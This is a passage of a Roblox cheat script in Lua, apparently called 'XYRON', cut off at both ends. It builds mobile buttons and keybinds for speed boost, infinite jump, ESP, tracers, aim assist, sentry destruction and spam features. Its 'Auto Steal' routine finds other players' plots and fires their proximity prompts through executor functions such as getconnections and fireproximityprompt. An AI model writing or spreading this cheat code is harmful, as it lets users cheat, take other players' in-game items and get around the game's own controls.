btn.TextColor3 = Color3.fromRGB(25, 25, 25)
st.Color = Color3.fromRGB(211, 211, 211)
st.Transparency = 0.35
end
	end
	styleMode(St.activeMode == name)
	local dragging, dragStart, startPos, moved = false, nil, nil, false
	local movedDistance = 0
	local TAP_MAX = 22
	btn.InputBegan:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
moved = false
movedDistance = 0
dragStart = input.Position
startPos = holder.Position
end
	end)
	btn.InputChanged:Connect(function(input)
if not dragging or not dragStart then return end
if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
local d = input.Position - dragStart
movedDistance = d.Magnitude
if movedDistance > 8 then moved = true end
if not St.guiLock and moved then
holder.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end
	end)
	local function pick()
setActiveMode(name)
-- refresh all mode styles
for n, e in pairs(modeRefs) do
if e and e.btn and e.style then
e.style(St.activeMode == n)
elseif e and e.btn then
local on = St.activeMode == n
e.btn.BackgroundColor3 = on and Color3.fromRGB(212, 212, 212) or Color3.fromRGB(255, 255, 255)
e.btn.TextColor3 = on and Color3.fromRGB(23, 23, 23) or Color3.fromRGB(25, 25, 25)
end
end
styleMode(true)
	end
	btn.InputEnded:Connect(function(input)
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
if not dragging then return end
dragging = false
if not moved and movedDistance < TAP_MAX then
pick()
elseif moved and not St.guiLock then
savePos(holder, "M_" .. name)
end
movedDistance = 0
dragStart = nil
	end)
	btn.MouseButton1Click:Connect(function()
if moved then return end
pick()
	end)
	btn.Activated:Connect(function()
if moved then return end
pick()
	end)
	modeRefs[name] = { holder = holder, btn = btn, style = styleMode }
end


function makeActBtn(key, label, pos, cb)
	-- Mobile button: dễ bấm — steal/sentry/drop/insta/tp cùng độ nhạy
	local baseSz = (St.btnSizes[key] or 50)
	if key == "steal" or key == "sentry" then
baseSz = math.max(baseSz, 56)
	end
	local sz = math.max(28, math.floor(baseSz * (St.btnScale or 1)))
	local holder = Instance.new("Frame")
	holder.Name = "A_" .. key
	holder.Size = UDim2.new(0, sz, 0, sz)
	holder.Position = pos
	holder.BackgroundTransparency = 1
	holder.Active = true -- nhận touch
	holder.ZIndex = 50
	holder.Parent = ActGui
	local btn = Instance.new("TextButton")
	btn.Size = UDim2.new(1, 0, 1, 0)
	btn.BackgroundColor3 = Color3.fromRGB(12, 12, 12)
	btn.Text = label
	btn.TextColor3 = Color3.fromRGB(255, 255, 255)
	btn.TextSize = math.clamp(math.floor(sz * 0.22), 10, 16)
	btn.Font = Enum.Font.GothamBold
	btn.TextWrapped = true
	btn.AutoButtonColor = false
	btn.Active = true
	btn.Selectable = true
	btn.Modal = false
	btn.ZIndex = 100
	btn.Parent = holder
	-- Action buttons: shape từ Settings (Round/Box/Square)
	applyCorner(btn, St.btnShape)
	do
local oldS = btn:FindFirstChildOfClass("UIStroke")
if oldS then oldS:Destroy() end
local s = Instance.new("UIStroke")
s.Name = "BtnBorder"
s.Color = Color3.fromRGB(221, 221, 221)
s.Thickness = 2
s.Transparency = 0.15
s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
s.Parent = btn
	end
	applyEmpireBtnBg(btn, ({drop=1,insta=2,tp=3,sentry=4,steal=5})[key] or 5)
	applyCornerToChildren(btn, St.btnShape)
	local bgImg = btn:FindFirstChild("BtnBgImage")
	if bgImg then
bgImg.Active = false
bgImg.Selectable = false
bgImg.ZIndex = 0
	end
	-- Chữ luôn hiện: TextButton text + label đè trên ảnh
	btn.TextTransparency = 0
	btn.TextColor3 = Color3.fromRGB(255, 255, 255)
	local oldL = btn:FindFirstChild("BtnTextOverlay")
	if oldL then oldL:Destroy() end
	local tl = Instance.new("TextLabel")
	tl.Name = "BtnTextOverlay"
	tl.BackgroundTransparency = 1
	tl.Size = UDim2.new(1, -4, 1, -4)
	tl.Position = UDim2.new(0, 2, 0, 2)
	tl.Text = label
	tl.TextColor3 = Color3.fromRGB(255, 255, 255)
	tl.TextStrokeTransparency = 0.35
	tl.TextStrokeColor3 = Color3.new(0, 0, 0)
	tl.Font = Enum.Font.GothamBold
	tl.TextScaled = true
	tl.TextWrapped = true
	tl.ZIndex = (btn.ZIndex or 100) + 5
	tl.Active = false
	tl.Parent = btn
	-- ẩn text gốc tránh double (giữ overlay)
	btn.TextTransparency = 1
	local dragging, dragStart, startPos = false, nil, nil
	local movedDistance = 0
	local TAP_MAX = 22 -- dễ bấm / dễ kéo hơn
	local dragThresh = 8 -- kéo nhạy, không nặng
	btn.InputBegan:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
movedDistance = 0
dragStart = input.Position
startPos = holder.Position
end
	end)
	-- UIS global = mượt hơn InputChanged trên button
	UIS.InputChanged:Connect(function(input)
if not dragging or not dragStart then return end
if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
local d = input.Position - dragStart
movedDistance = d.Magnitude
if St.guiLock then return end
if movedDistance > dragThresh then
holder.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
	end)
	btn.InputEnded:Connect(function(input)
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
if not dragging then return end
dragging = false
local tapLimit = TAP_MAX
-- steal/sentry/drop/insta/tp: dễ bấm hơn
if key == "steal" or key == "sentry" or key == "drop" or key == "insta" or key == "tp" then
tapLimit = 48
end
if movedDistance < tapLimit then
if cb then
btn:SetAttribute("_lastTap", tick())
pcall(cb)
if key == "sentry" then
if _G.XYRONRefreshSentryBtn then pcall(_G.XYRONRefreshSentryBtn) end
elseif key == "steal" then
if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
end
end
else
if not St.guiLock then
savePos(holder, "A_" .. key)
end
end
movedDistance = 0
dragStart = nil
	end)
	local function backupClick()
local last = btn:GetAttribute("_lastTap") or 0
if tick() - last < 0.15 then return end
btn:SetAttribute("_lastTap", tick())
if cb then pcall(cb) end
if key == "sentry" and _G.XYRONRefreshSentryBtn then pcall(_G.XYRONRefreshSentryBtn) end
if key == "steal" and _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
	end
	btn.MouseButton1Click:Connect(backupClick)
	btn.Activated:Connect(backupClick)
	-- overlay không chặn click
	local ov = btn:FindFirstChild("BtnTextOverlay")
	if ov then ov.Active = false; ov.Selectable = false end

	-- STEAL / SENTRY: phản hồi ngay + màu xanh đậm
	if key == "steal" or key == "sentry" then
local function instantToggle()
local last = btn:GetAttribute("_lastTap") or 0
if tick() - last < 0.12 then return end
btn:SetAttribute("_lastTap", tick())
if key == "steal" then
local on = not (St.autoSteal == true)
if type(setAutoSteal) == "function" then pcall(setAutoSteal, on)
elseif type(_G.setAutoSteal) == "function" then pcall(_G.setAutoSteal, on)
else
St.autoSteal = on
autoStealEnabled = on
if on and type(startAutoSteal)=="function" then pcall(startAutoSteal)
elseif (not on) and type(stopAutoSteal)=="function" then pcall(stopAutoSteal) end
end
applyActBtnState(btn, St.autoSteal == true, "STEAL\nON", "AUTO\nSTEAL")
if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
else
local on = not (St.destroySentry == true)
if type(setDestroySentry) == "function" then pcall(setDestroySentry, on)
else St.destroySentry = on end
applyActBtnState(btn, St.destroySentry == true, "SENTRY\nON", "SENTRY")
if _G.XYRONRefreshSentryBtn then pcall(_G.XYRONRefreshSentryBtn) end
end
end
btn.MouseButton1Down:Connect(instantToggle)
btn.TouchTap:Connect(function() end) -- ensure touch focus
-- thay cb để InputEnded cũng dùng logic này
cb = instantToggle
	end

	actRefs[key] = { holder = holder, btn = btn }
end

function restorePos(holder, key, defaultPos)
	local t = St._btnPos and St._btnPos[key]
	if type(t) == "table" and t[1] ~= nil then
holder.Position = UDim2.new(tonumber(t[1]) or 0, tonumber(t[2]) or 0, tonumber(t[3]) or 0, tonumber(t[4]) or 0)
if t[5] and t[6] then
local s = tonumber(t[5])
local h = tonumber(t[6])
if s and h and s > 10 and h > 10 then
holder.Size = UDim2.new(0, s, 0, h)
end
end
	elseif defaultPos then
holder.Position = defaultPos
	end
end

function savePos(holder, key)
	St._btnPos = St._btnPos or {}
	St._btnPos[key] = {
holder.Position.X.Scale, holder.Position.X.Offset,
holder.Position.Y.Scale, holder.Position.Y.Offset,
holder.Size.X.Offset, holder.Size.Y.Offset
	}
	saveCfg()
end

function rebuildMobile()
	for _, e in pairs(modeRefs) do if e.holder then e.holder:Destroy() end end
	for _, e in pairs(actRefs) do if e.holder then e.holder:Destroy() end end
	modeRefs, actRefs = {}, {}
	makeModeBtn("Normal", 1)
	makeModeBtn("Lagger", 2)
	makeModeBtn("Custom", 3)
	-- Full Speed V2 GUI bar
	pcall(function()
if ModeGui then
for _, ch in ipairs(ModeGui:GetChildren()) do
if ch:IsA("Frame") and tostring(ch.Name):match("^M_") then
ch.Visible = false
end
end
end
if _G.XYRONBuildV2ModeBar then _G.XYRONBuildV2ModeBar() end
if St.speedOn then
currentSpeedValue = getActiveMoveSpeed()
pcall(startSpeedBoost)
end
	end)
	makeActBtn("drop", "DROP", UDim2.new(1, -150, 0.5, -40), function() runDrop() if _G.XYRONCounterOnDrop then pcall(_G.XYRONCounterOnDrop) end end)
	makeActBtn("insta", "INSTA\nRESET", UDim2.new(1, -80, 0.5, -40), doInstaReset)
	makeActBtn("tp", "TP\nDOWN", UDim2.new(1, -80, 0.5, 30), function() doTPDown(true) end)
	makeActBtn("sentry", "SENTRY", UDim2.new(1, -150, 0.5, 30), function()
local on = not (St.destroySentry == true)
if type(setDestroySentry) == "function" then
setDestroySentry(on)
else
St.destroySentry = on
end
if _G.XYRONRefreshSentryBtn then pcall(_G.XYRONRefreshSentryBtn) end
	end)
	makeActBtn("steal", "AUTO\nSTEAL", UDim2.new(1, -150, 0.5, 100), function()
local on = not (St.autoSteal == true)
if type(setAutoSteal) == "function" then
setAutoSteal(on)
elseif type(_G.setAutoSteal) == "function" then
_G.setAutoSteal(on)
else
St.autoSteal = on
autoStealEnabled = on
if on and startAutoSteal then startAutoSteal() elseif stopAutoSteal then stopAutoSteal() end
end
if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
if ToggleRefs and ToggleRefs.autoSteal and ToggleRefs.autoSteal.setVisual then
pcall(ToggleRefs.autoSteal.setVisual, St.autoSteal == true)
end
	end)
	-- restore saved positions
	for key, e in pairs(actRefs) do
if e.holder then restorePos(e.holder, "A_" .. key) end
	end
	for key, e in pairs(modeRefs) do
if e.holder then restorePos(e.holder, "M_" .. key) end
	end
	_G.XYRONRefreshModeBar()
	_G.XYRONRefreshSentryBtn()
	if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
end



-- Empire-style: nút ON = xanh đậm rõ, OFF = tối
function applyActBtnState(btn, on, onText, offText)
	if not btn then return end
	on = on and true or false
	if on then
-- Xanh đậm khi BẬT
btn.BackgroundColor3 = Color3.fromRGB(96, 96, 96)
btn.BackgroundTransparency = 0
btn.TextColor3 = Color3.fromRGB(255, 255, 255)
if onText then btn.Text = onText end
local bgImg = btn:FindFirstChild("BtnBgImage")
if bgImg then bgImg.ImageTransparency = 0.75 end
local dim = btn:FindFirstChild("BtnDim")
if not dim then
dim = Instance.new("Frame")
dim.Name = "BtnDim"
dim.Size = UDim2.new(1, 0, 1, 0)
dim.BorderSizePixel = 0
dim.ZIndex = (btn.ZIndex or 100) + 1
dim.Active = false
dim.Parent = btn
local dc = Instance.new("UICorner")
dc.CornerRadius = UDim.new(0, 8)
dc.Parent = dim
end
dim.BackgroundColor3 = Color3.fromRGB(89, 89, 89)
dim.BackgroundTransparency = 0.15
dim.Visible = true
local tl = btn:FindFirstChild("BtnTextOverlay")
if tl then
if onText then tl.Text = onText end
tl.TextColor3 = Color3.fromRGB(255, 255, 255)
tl.TextStrokeTransparency = 0.2
tl.ZIndex = (btn.ZIndex or 100) + 6
end
local st = btn:FindFirstChild("BtnBorder") or btn:FindFirstChildOfClass("UIStroke")
if st then st.Color = Color3.fromRGB(198, 198, 198); st.Transparency = 0; st.Thickness = 2.5 end
	else
btn.BackgroundColor3 = C.btnOff or Color3.fromRGB(16, 16, 16)
btn.BackgroundTransparency = 0.35
btn.TextColor3 = Color3.fromRGB(255, 255, 255)
if offText then btn.Text = offText end
local bgImg = btn:FindFirstChild("BtnBgImage")
if bgImg then bgImg.ImageTransparency = 0.08 end
local dim = btn:FindFirstChild("BtnDim")
if dim then
dim.BackgroundColor3 = Color3.new(0, 0, 0)
dim.BackgroundTransparency = 0.45
end
local tl = btn:FindFirstChild("BtnTextOverlay")
if tl then
if offText then tl.Text = offText end
tl.TextColor3 = Color3.fromRGB(255, 255, 255)
tl.TextStrokeTransparency = 0.35
end
local st = btn:FindFirstChildOfClass("UIStroke")
if st then st.Color = Color3.fromRGB(210, 210, 210); st.Transparency = 0.2; st.Thickness = 1.6 end
	end
end

function _G.XYRONRefreshStealBtn()
	local e = actRefs and actRefs.steal
	if not e or not e.holder then return end
	local show = (St.showStealBtn ~= false)
	e.holder.Visible = show
	if e.btn then
e.btn.Visible = show
applyActBtnState(e.btn, St.autoSteal == true, "STEAL\nON", "AUTO\nSTEAL")
	end
end

function _G.XYRONRefreshSentryBtn()
	local e = actRefs and actRefs.sentry
	if e and e.btn then
applyActBtnState(e.btn, St.destroySentry == true, "SENTRY\nON", "SENTRY")
	end
end


function _G.XYRONRefreshModeBar()
	for n, e in pairs(modeRefs) do
if e and e.btn then
local on = St.activeMode == n
applyCorner(e.btn, "Pill")
if on then
e.btn.BackgroundColor3 = C.modeOnBg or Color3.fromRGB(191, 191, 191)
e.btn.BackgroundTransparency = 0
e.btn.TextColor3 = C.modeOnTxt or Color3.fromRGB(255, 255, 255)
local tl = e.btn:FindFirstChild("BtnTextOverlay")
if tl then
tl.TextColor3 = Color3.fromRGB(255, 255, 255)
tl.Text = n
end
local st = e.btn:FindFirstChildOfClass("UIStroke")
if st then st.Color = Color3.fromRGB(221, 221, 221); st.Transparency = 0.05 end
else
e.btn.BackgroundColor3 = C.modeOffBg or Color3.fromRGB(255, 255, 255)
e.btn.BackgroundTransparency = 0
e.btn.TextColor3 = C.modeOffTxt or Color3.fromRGB(25, 25, 25)
local tl = e.btn:FindFirstChild("BtnTextOverlay")
if tl then
tl.TextColor3 = Color3.fromRGB(25, 25, 25)
tl.Text = n
end
local st = e.btn:FindFirstChildOfClass("UIStroke")
if st then st.Color = Color3.fromRGB(201, 201, 201); st.Transparency = 0.2 end
end
end
	end
end

-- Cập nhật size + shape TRỰC TIẾP (không destroy → giữ vị trí kéo)
_G.XYRONForceApplyShape = function(shape)
	shape = shape or (St and St.btnShape) or "Square"
	if St then St.btnShape = shape end
	local refs = actRefs
	if type(refs) ~= "table" then return end
	for key, e in pairs(refs) do
if e and e.btn then
pcall(function()
applyCorner(e.btn, shape)
if applyCornerToChildren then applyCornerToChildren(e.btn, shape) end
end)
end
	end
end

function _G.XYRONUpdateMobileVisuals()
	for n, e in pairs(modeRefs) do
if e and e.holder and e.btn then
local sc = tonumber(St.btnScale) or 1
local w = math.max(80, math.floor(98 * sc))
local h = math.max(32, math.floor(36 * sc))
e.holder.Size = UDim2.new(0, w, 0, h)
e.btn.TextSize = math.clamp(math.floor(h * 0.36), 11, 14)
local c = e.btn:FindFirstChildOfClass("UICorner") or Instance.new("UICorner", e.btn)
c.CornerRadius = UDim.new(0, 12) -- V2 bo góc chữ nhật
if e.style then e.style(St.activeMode == n) end
end
	end
	for key, e in pairs(actRefs) do
if e and e.holder and e.btn then
local base = (St.btnSizes[key] or 50)
if key == "steal" or key == "sentry" then base = math.max(base, 56) end
local sz = math.max(28, math.floor(base * (St.btnScale or 1)))
e.holder.Size = UDim2.new(0, sz, 0, sz)
e.btn.TextSize = math.clamp(math.floor(sz * 0.22), 10, 16)
applyCorner(e.btn, St.btnShape or "Round")
applyCornerToChildren(e.btn, St.btnShape or "Round")
-- viền
local s = e.btn:FindFirstChild("BtnBorder") or e.btn:FindFirstChildOfClass("UIStroke")
if not s then
s = Instance.new("UIStroke")
s.Name = "BtnBorder"
s.Parent = e.btn
end
s.Color = Color3.fromRGB(221, 221, 221)
s.Thickness = 2
s.Transparency = 0.15
end
	end
	if _G.XYRONRefreshModeBar then pcall(_G.XYRONRefreshModeBar) end
	if _G.XYRONRefreshSentryBtn then pcall(_G.XYRONRefreshSentryBtn) end
	if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
	-- Scale Speed V2 mode bar
	pcall(function()
local gui = PlayerGui:FindFirstChild("XYRONV2ModeBar")
if not gui then return end
local sc = tonumber(St.btnScale) or 1
local modeSz = tonumber(St.btnSizes and St.btnSizes.mode) or 50
-- Size Speed 3Mode: tăng chiều cao; width ổn định
local h = math.max(28, math.floor(modeSz * sc))
local w = math.max(72, math.floor(88 * sc))
for _, holder in ipairs(gui:GetChildren()) do
if holder:IsA("Frame") and holder.Name:match("^V2MH_") then
holder.Size = UDim2.new(0, w, 0, h)
local btn = holder:FindFirstChildWhichIsA("TextButton")
if btn then
btn.TextSize = math.clamp(math.floor(h * 0.36), 9, 16)
end
end
end
	end)
end

function _G.XYRONApplyMobile()
	ModeGui.Enabled = St.mobileBtns == true
	ActGui.Enabled = St.mobileBtns == true
	local hasMode = next(modeRefs) ~= nil
	local hasAct = next(actRefs) ~= nil
	if not hasMode or not hasAct then
rebuildMobile()
	end
	-- luôn áp shape/size (Box/Round/Square) kể cả khi đã có nút
	if _G.XYRONUpdateMobileVisuals then pcall(_G.XYRONUpdateMobileVisuals) end
end
function _G.XYRONResetMobilePos()
	St._btnPos = {}
	rebuildMobile()
	pcall(saveCfg)
end
_G.XYRONApplyMobile()

----------------------------------------------------------------
-- KEYBINDS (Drop / TP / Insta / Mode) — no menu toggle key
----------------------------------------------------------------
UIS.InputBegan:Connect(function(input, gp)
	if gp or listening then return end
	if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
	local k = input.KeyCode
	if k == St.keys.Drop then runDrop()
	elseif k == St.keys.TPDown then doTPDown(true)
	elseif k == St.keys.InstaReset then doInstaReset()
	elseif k == St.keys.DestroySentry then setDestroySentry(not St.destroySentry)
	elseif St.keys.AutoSteal and k == St.keys.AutoSteal then
if type(setAutoSteal) == "function" then
setAutoSteal(not (St.autoSteal == true))
-- sync toggle UI
if ToggleRefs and ToggleRefs.autoSteal and ToggleRefs.autoSteal.setVisual then
pcall(ToggleRefs.autoSteal.setVisual, St.autoSteal == true)
end
end
	else
for name, m in pairs(St.modes) do
if m.key == k then setActiveMode(name) break end
end
	end
end)

----------------------------------------------------------------
-- BOOT
----------------------------------------------------------------

-- ============================================================
-- REAPPLY ALL LOGIC (fix/rejoin/respawn) — không nút ảo
-- ============================================================
function reapplyAllLogic(reason)
	reason = tostring(reason or "boot")
	-- Speed
	pcall(function()
if St.speedOn then
-- force restart loop
if speedConnection then
pcall(function() speedConnection:Disconnect() end)
speedConnection = nil
end
startSpeedBoost()
if St.activeMode and setActiveMode then setActiveMode(St.activeMode) end
else
if stopSpeedBoost then stopSpeedBoost() end
end
	end)
	-- Inf Jump
	pcall(function()
if St.infJump then
InfJumpState.enabled = true
InfJumpState.mode = St.infJumpMode or "hold"
if startInfJump then startInfJump() elseif setInfJump then setInfJump(true) end
else
if stopInfJump then stopInfJump() end
end
	end)
	-- Anti ragdoll
	pcall(function()
if St.antiRagdoll then
if AntiRagdollV2 then AntiRagdollV2.Enabled = true end
if startAntiRagdoll then startAntiRagdoll() end
else
if stopAntiRagdoll then stopAntiRagdoll() end
end
	end)
	-- Anti FX flags
	pcall(function()
if AntiFX then
AntiFX.gummy = true
AntiFX.boogie = true
AntiFX.paint = true
St.antiGummy = true
St.antiBoogie = true
St.antiPaint = true
end
	end)
	-- Tool aim + rehook
	pcall(function()
if St.toolAim then
aimOn = true
local char = LP.Character
if char and watchTools then watchTools(char) end
local bp = LP:FindFirstChild("Backpack")
if bp and watchTools then watchTools(bp) end
else
aimOn = false
end
	end)
	-- Destroy sentry
	pcall(function()
if St.destroySentry and setDestroySentry then setDestroySentry(true) end
	end)
	-- ESP / tracer / antilag
	pcall(function() if St.esp and setESP then setESP(true) end end)
	pcall(function() if St.tracer and setTracer then setTracer(true) end end)
	pcall(function() if St.antiLag and setAntiLag then setAntiLag(true) end end)
	-- Spam
	pcall(function() if St.spamLaser and setSpamLaser then setSpamLaser(true) end end)
	pcall(function() if St.spamPaint and setSpamPaint then setSpamPaint(true) end end)
	-- Auto steal
	pcall(function()
if St.autoSteal then
if type(setAutoSteal) == "function" then setAutoSteal(true) end
if _G.XYRONSyncAutoSteal then pcall(_G.XYRONSyncAutoSteal) end
end
	end)
	-- Ragdoll TP
	pcall(function()
	end)
	-- Mobile buttons
	pcall(function()
if ModeGui then ModeGui.Enabled = St.mobileBtns == true end
if ActGui then ActGui.Enabled = St.mobileBtns == true end
if _G.XYRONApplyMobile then pcall(_G.XYRONApplyMobile) end
	end)
	-- Sync toggle UI + ép logic chạy nếu đang ON
	pcall(function()
for name, ref in pairs(ToggleRefs or {}) do
if ref and St[name] ~= nil then
local on = St[name] == true
if ref.setVisual then
pcall(ref.setVisual, on)
end
end
end
	end)
end
_G.XYRONReapplyAllLogic = reapplyAllLogic


-- Re-apply ALL saved states so toggles that show ON actually work
pcall(function() setAntiGummy(St.antiGummy ~= false) end)
pcall(function() setAntiBoogie(St.antiBoogie ~= false) end)
pcall(function() setAntiPaint(St.antiPaint ~= false) end)
pcall(function() setAntiRagdoll(St.antiRagdoll == true) end)
pcall(function() setToolAim(St.toolAim ~= false) end)
pcall(function() setInfJump(St.infJump ~= false) end)
pcall(function() setDestroySentry(St.destroySentry == true) end)
pcall(function() setSpeedOn(St.speedOn ~= false) end)
pcall(function() setActiveMode(St.activeMode or "Normal") end)
pcall(function() setESP(St.esp == true) end)
pcall(function() setTracer(St.tracer == true) end)
pcall(function() setAntiLag(St.antiLag == true) end)
pcall(function() setSpamLaser(St.spamLaser == true) end)
pcall(function() setSpamPaint(St.spamPaint == true) end)
-- Auto Steal after setups exist
task.defer(function()
	pcall(function()
if type(setAutoSteal) == "function" then
setAutoSteal(St.autoSteal == true)
end
if St.autoSteal and _G.XYRONSyncAutoSteal then
pcall(_G.XYRONSyncAutoSteal)
end
	end)
end)
pcall(applyMenuScale)
pcall(function() setTab("Player") end)
task.defer(function()
	task.wait(0.6)
	pcall(function() if reapplyAllLogic then reapplyAllLogic("boot") end end)
end)
task.defer(function()
	-- rejoin server: re-apply sau 2s (chờ character/plot load)
	task.wait(2)
	pcall(function() if reapplyAllLogic then reapplyAllLogic("boot-delayed") end end)
end)
-- Sync toggle UI to match actual state
task.defer(function()
	-- sync toggle UI
	for name, ref in pairs(ToggleRefs or {}) do
if ref and ref.set and St[name] ~= nil then
pcall(function() ref.set(St[name] == true) end)
end
	end
	-- force-apply runtime features (sau load / rejoin) — logic thật, không chỉ UI
	pcall(function() if St.speedOn and startSpeedBoost then startSpeedBoost() end end)
	pcall(function() if St.antiRagdoll and startAntiRagdoll then startAntiRagdoll() end end)
	pcall(function()
if St.infJump then
InfJumpState.enabled = true
InfJumpState.mode = St.infJumpMode or "hold"
end
	end)
	pcall(function() if St.toolAim and setToolAim then setToolAim(true) end end)
	pcall(function()
if ModeGui then ModeGui.Enabled = St.mobileBtns == true end
if ActGui then ActGui.Enabled = St.mobileBtns == true end
if next(modeRefs) == nil or next(actRefs) == nil then
if _G.XYRONApplyMobile then _G.XYRONApplyMobile() end
end
	end)
	pcall(function() if St.activeMode and setActiveMode then setActiveMode(St.activeMode) end end)
	pcall(function() if St.autoSteal and type(setAutoSteal) == "function" then setAutoSteal(true) end end)
	pcall(function() if St.destroySentry and setDestroySentry then setDestroySentry(true) end end)
end)


-- Re-apply features on respawn / rejoin (full logic, không nút ảo)
if _G._XYRONCharReapplyConn then
	pcall(function() _G._XYRONCharReapplyConn:Disconnect() end)
	_G._XYRONCharReapplyConn = nil
end
_G._XYRONCharReapplyConn = LP.CharacterAdded:Connect(function(char)
	task.wait(0.4)
	pcall(function()
if reapplyAllLogic then
reapplyAllLogic("CharacterAdded")
else
if St.speedOn and startSpeedBoost then
if speedConnection then pcall(function() speedConnection:Disconnect() end); speedConnection = nil end
startSpeedBoost()
end
if St.infJump and setInfJump then setInfJump(true) end
if St.antiRagdoll and startAntiRagdoll then startAntiRagdoll() end
if St.toolAim and setToolAim then setToolAim(true) end
if St.autoSteal and _G.XYRONSyncAutoSteal then pcall(_G.XYRONSyncAutoSteal) end
end
	end)
end)

print("[XYRON Full] Player(Anti+Speed S2+Aim+Drop+Insta) | ESP | Settings mobile/lock/shape/size")



-- ============================================================
-- EXTENSION: InfJump 2-mode | Auto Steal V1/V2 | Steal Bar | Panel TP
-- ============================================================

-- InfJump mode: hold | manual
St.infJumpMode = St.infJumpMode or "hold"
-- setInfJumpMode already defined above

function isMyPlot(plotName)
	local plots = workspace:FindFirstChild("Plots")
	local plot = plots and plots:FindFirstChild(plotName)
	if not plot then return false end
	local sign = plot:FindFirstChild("PlotSign")
	local yb = sign and sign:FindFirstChild("YourBase")
	return yb and yb:IsA("BillboardGui") and yb.Enabled
end

function findStealPrompt()
	local char = LP.Character
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if not root then return nil, nil end
	local radius = St.stealRadius or 60
	local best, bestDist, bestPart = nil, math.huge, nil
	local function consider(d)
if not isStealAction(d) then return end
if d.Enabled == false then return end
if LP.Character and d:IsDescendantOf(LP.Character) then return end
local part = d.Parent
local basePart = part and (part:IsA("BasePart") and part
or part:FindFirstChildWhichIsA("BasePart", true)
or d:FindFirstAncestorWhichIsA("BasePart"))
if not basePart then return end
local plot = d
for _ = 1, 8 do
if not plot.Parent or plot.Parent == workspace then break end
plot = plot.Parent
if isOwnPlot(plot) then return end
end
local dist = (basePart.Position - root.Position).Magnitude
if dist <= radius and dist < bestDist then
best, bestDist, bestPart = d, dist, basePart
end
	end
	local plots = workspace:FindFirstChild("Plots") or workspace:FindFirstChild("plots")
	if plots then
for _, plot in ipairs(plots:GetChildren()) do
if not isOwnPlot(plot) then
for _, d in ipairs(plot:GetDescendants()) do
if d:IsA("ProximityPrompt") then consider(d) end
end
end
end
	else
for _, d in ipairs(workspace:GetDescendants()) do
if d:IsA("ProximityPrompt") then consider(d) end
end
	end
	return best, bestPart
end

function fireSteal(prompt)
	if not prompt then return end
	if not StealA.data[prompt] then
StealA.data[prompt] = { hold = {}, trigger = {} }
if getconnections then
pcall(function()
for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan) or {}) do
if c.Function then table.insert(StealA.data[prompt].hold, c.Function) end
end
for _, c in ipairs(getconnections(prompt.Triggered) or {}) do
if c.Function then table.insert(StealA.data[prompt].trigger, c.Function) end
end
end)
end
	end
	local data = StealA.data[prompt]
	for _, fn in ipairs(data.hold) do task.spawn(fn) end
	for _, fn in ipairs(data.trigger) do task.spawn(fn) end
	if #data.hold == 0 and #data.trigger == 0 and fireproximityprompt then
pcall(function() fireproximityprompt(prompt) end)
	end
end

function executeStealV1(prompt, part)
	if StealA.busy or not prompt then return end
	StealA.busy = true
	local dur = St.stealDuration or 1.4
	local pauseOn = St.stealPause == true
	local pausePct = (St.stealPausePct or 75) / 100
	local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
	local function stillInRange()
if not prompt or not prompt.Parent or not part or not part.Parent then return false end
local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not r then return false end
return (r.Position - part.Position).Magnitude <= (St.stealRadius or 60)
	end
	local function closeEnough()
local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not r or not part then return false end
return (r.Position - part.Position).Magnitude <= 3
	end

	task.spawn(function()
-- hold begin
for _, fn in ipairs((StealA.data[prompt] and StealA.data[prompt].hold) or {}) do
task.spawn(fn)
end
if fireproximityprompt then pcall(function() fireproximityprompt(prompt, dur) end) end

if pauseOn then
-- 0 → pausePct, wait close, then → 100%
local t0 = tick()
while tick() - t0 < dur * pausePct do
if not StealA.enabled or not stillInRange() then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
local p = (tick() - t0) / dur
_G.XYRONStealBar.Set(math.clamp(p, 0, pausePct), "STEALING")
task.wait()
end
_G.XYRONStealBar.Set(pausePct, "WAIT")
-- wait until close
while StealA.enabled and stillInRange() and not closeEnough() do
_G.XYRONStealBar.Set(pausePct, "WAIT")
task.wait(0.05)
end
if not StealA.enabled or not stillInRange() then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
local t1 = tick()
local remain = dur * (1 - pausePct)
while tick() - t1 < remain do
if not StealA.enabled or not stillInRange() then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
local p = pausePct + (tick() - t1) / remain * (1 - pausePct)
_G.XYRONStealBar.Set(p, "STEALING")
task.wait()
end
else
-- continuous 0-100 loop while in radius
while StealA.enabled and stillInRange() do
local t0 = tick()
while tick() - t0 < dur do
if not StealA.enabled or not stillInRange() then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
_G.XYRONStealBar.Set((tick() - t0) / dur, "STEALING")
task.wait()
end
_G.XYRONStealBar.Set(1, "SUCCESS")
fireSteal(prompt)
_G.XYRONStealBar.Reset() -- 100% → 0 ngay, loop tiếp trong radius
end
StealA.busy = false
return
end
